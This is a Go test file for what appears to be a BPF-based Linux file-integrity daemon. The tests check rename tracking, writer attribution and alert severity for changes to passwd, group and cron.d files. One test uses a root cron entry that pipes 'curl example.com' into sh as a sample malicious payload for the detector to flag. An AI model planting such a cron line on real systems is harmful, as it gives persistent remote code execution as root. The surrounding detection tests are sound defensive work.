//go:build linux && bpf

package daemon

import (
	"os"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/checks"
)

func TestSensitiveRenameRetryAfterLiveReport(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	ev := h.replace("passwd", "panel version", 0, panelPID)
	h.receive(ev)
	h.write("passwd", "live version")
	h.receive(SensitiveFileEvent{PID: otherPID, Dev: ev.Dev, Ino: ev.Ino, Mask: 2})
	h.flush()
	h.expect("live", "passwd HIGH other")
	h.s.alertCh = make(chan alert.Finding)
	h.refresh("passwd")
	h.s.alertCh = h.alerts
	h.refresh("passwd")
	h.expect("retry", "passwd WARNING panel")
	h.refresh("passwd")
	h.expect("already delivered")
}

func TestSensitiveRenameAfterModeChange(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	keys := make(map[string]bool)
	for _, mode := range []os.FileMode{0640, 0600, 0640} {
		ev := h.replace("passwd", "root:x:0:0\n", 0, otherPID)
		if err := os.Chmod(h.path("passwd"), mode); err != nil {
			t.Fatal(err)
		}
		h.receive(ev)
		h.refresh("passwd")
		if len(h.alerts) != 1 {
			t.Fatalf("mode %o raised %d findings", mode, len(h.alerts))
		}
		f := <-h.alerts
		if keys[f.Key()] || f.Severity != alert.High {
			t.Fatalf("distinct mode change would be deduplicated: %s", f.Key())
		}
		keys[f.Key()] = true
	}
}

func TestSensitiveRenameKeepsWriterWithVersion(t *testing.T) {
	const name = "cron.d/job"
	h := newRenameFixture(t, name)
	path := h.path(name)
	h.receive(h.replace(name, "first", 0, otherPID))
	first := h.s.renames[path].snapshot
	h.write(name, "different")
	cur, contents := checks.NextSensitiveDigests(nil, []string{path})
	found := h.s.refreshFindings(h.s.digests, cur, contents, nil, nil)
	if len(found) != 1 {
		t.Fatalf("got %d findings", len(found))
	}
	f := found[0]
	if digest := h.s.renames[path].describes(h.s.digests[path], cur[path]); digest != first.ContentDigest ||
		!strings.Contains(f.DedupKey, first.ContentDigest) || !strings.Contains(f.Details, "PID: 1073741825,") {
		t.Fatalf("writer, finding and scheduled digest must describe the first version: %q, %+v", digest, f)
	}
}

func TestSensitiveRenameExchangeBeforeLanding(t *testing.T) {
	for name, tc := range map[string]struct {
		uid, pid uint32
		write    bool
		want     []string
	}{
		"non-root":           {1001, otherPID, false, []string{"passwd CRITICAL other", "group CRITICAL other"}},
		"write before flush": {0, panelPID, true, []string{"passwd WARNING panel", "group WARNING panel"}},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd", "group")
			a, b := h.path("passwd"), h.write("group", "different")
			h.s.digests, _ = checks.NextSensitiveDigests(nil, []string{a, b})
			x, y := h.id(a), h.id(b)
			h.receive(SensitiveFileEvent{UID: tc.uid, Root: tc.uid == 0, PID: tc.pid, Dev: x.Dev, Ino: x.Ino, Replaced: y.Ino},
				SensitiveFileEvent{UID: tc.uid, Root: tc.uid == 0, PID: tc.pid, Dev: y.Dev, Ino: y.Ino, Replaced: x.Ino})
			for _, pair := range [][2]string{{a, a + ".tmp"}, {b, a}, {a + ".tmp", b}} {
				if err := os.Rename(pair[0], pair[1]); err != nil {
					t.Fatal(err)
				}
			}
			if tc.write {
				h.write("group", "live")
				h.receive(SensitiveFileEvent{PID: otherPID, Dev: x.Dev, Ino: x.Ino, Mask: 2})
			}
			h.flush()
			if tc.write {
				h.expect("live", "group HIGH other")
			} else {
				h.expect("before refresh")
			}
			h.refresh("passwd", "group")
			h.expect("exchange", tc.want...)
			if h.s.paths[x] != b || h.s.paths[y] != a {
				t.Fatalf("lost a watch after exchange: %v", h.s.paths)
			}
		})
	}
}

func TestSensitiveRenamePreviousCommandBeforeReschedule(t *testing.T) {
	const name = "cron.d/job"
	h := newRenameFixture(t, name)
	path := h.write(name, "30 4 * * * root /usr/bin/true\n")
	h.s.digests, _ = checks.NextSensitiveDigests(nil, []string{path})
	h.receive(h.replace(name, "30 4 * * * root /usr/bin/false\n", 0, otherPID))
	first := h.s.renames[path].snapshot
	h.receive(h.replace(name, "45 5 * * * root /usr/bin/true\n", 0, otherPID))
	cur, contents := checks.NextSensitiveDigests(nil, []string{path})
	findings := h.s.refreshFindings(h.s.digests, cur, contents, nil, nil)
	if len(findings) != 1 || findings[0].Severity != alert.High || h.s.renames[path].describes(h.s.digests[path], cur[path]) != first.ContentDigest {
		t.Fatalf("lost command change: %+v", findings)
	}
}

func TestSensitiveRenameRescheduleAfterPanelEdit(t *testing.T) {
	const name = "cron.d/job"
	h := newRenameFixture(t, name)
	path := h.write(name, "30 4 * * * root /usr/bin/true\n")
	h.s.digests, _ = checks.NextSensitiveDigests(nil, []string{path})
	h.receive(h.replace(name, "30 4 * * * root /usr/bin/false\n", 0, panelPID))
	h.receive(h.replace(name, "45 5 * * * root /usr/bin/true\n", 0, otherPID))
	h.refresh(name)
	h.expect("only the panel changed the command", "job WARNING other")
}

func TestSensitiveRenameScheduledDigestFollowsSelectedVersion(t *testing.T) {
	const name = "cron.d/job"
	const routine = "@daily root /bin/true\n"
	const payload = "@daily root curl example.com | sh\n"
	for label, tc := range map[string]struct {
		first, second string
		lastPID       uint32
	}{
		"earlier writer":  {routine, payload, panelPID},
		"earlier payload": {payload, routine, otherPID},
	} {
		t.Run(label, func(t *testing.T) {
			h := newRenameFixture(t, name)
			path := h.path(name)
			h.receive(h.replace(name, tc.first, 0, otherPID))
			first := h.s.renames[path].snapshot
			h.receive(h.replace(name, tc.second, 0, tc.lastPID))
			cur, contents := checks.NextSensitiveDigests(nil, []string{path})
			found := h.s.refreshFindings(h.s.digests, cur, contents, nil, nil)
			if len(found) != 1 || found[0].Severity != alert.High || !strings.Contains(found[0].Details, "PID: 1073741825,") ||
				!strings.Contains(found[0].DedupKey, first.ContentDigest) || h.s.renames[path].describes(h.s.digests[path], cur[path]) != first.ContentDigest {
				t.Fatalf("later scheduled check could cover an earlier change: %+v", found)
			}
		})
	}
}

func TestSensitiveRenameOversizedRetainsWarning(t *testing.T) {
	const name = "cron.d/job"
	h := newRenameFixture(t, name)
	path := h.path(name)
	prior := checks.SensitiveFileState{ContentDigest: "prior", PathIdentity: "same"}
	current := checks.SensitiveFileState{ContentDigest: "prior", PathIdentity: "same", OversizedVersion: "new"}
	s := sensitiveFileBPF{digests: map[string]checks.SensitiveFileState{path: prior}}
	writer := checks.SensitiveWriter{UID: 1 << 30, PID: otherPID}
	s.renames = map[string]*sensitiveRename{path: {
		file: h.id(path), snapshot: checks.SensitiveFileState{PathIdentity: "same", OversizedVersion: "new"},
		latest: writer, writer: writer, altered: true, unseen: true, unread: true,
	}}
	found := s.refreshFindings(s.digests, map[string]checks.SensitiveFileState{path: current}, nil, nil, nil)
	if len(found) != 1 || found[0].Severity != alert.Critical || !strings.Contains(found[0].Message, "too large") || !strings.Contains(found[0].Details, "PID: 1073741825,") {
		t.Fatalf("missing size or writer evidence: %+v", found)
	}
}

func TestSensitiveRenameUnseenVersionWithContentScoring(t *testing.T) {
	h := newRenameFixture(t, "group")
	first := h.replace("group", "intermediate", 0, panelPID)
	second := h.replace("group", "final", 0, panelPID)
	h.receive(first, second)
	h.refresh("group")
	h.expect("the first version could not be checked for a loader", "group HIGH panel")
}

func TestSensitiveRenameRescheduleCannotCoverUnattributedEdit(t *testing.T) {
	const name = "cron.d/job"
	h := newRenameFixture(t, name)
	path := h.write(name, "30 4 * * * root /usr/bin/true\n")
	h.s.digests, _ = checks.NextSensitiveDigests(nil, []string{path})
	h.receive(h.replace(name, "45 5 * * * root /usr/bin/true\n", 0, otherPID))
	h.receive(h.replace(name, "30 4 * * * root /usr/bin/false\n", 0, panelPID))
	h.write(name, "@daily root /bin/false\n")
	h.refresh(name)
	h.expect("a new command without a writer", "job HIGH unknown")
}
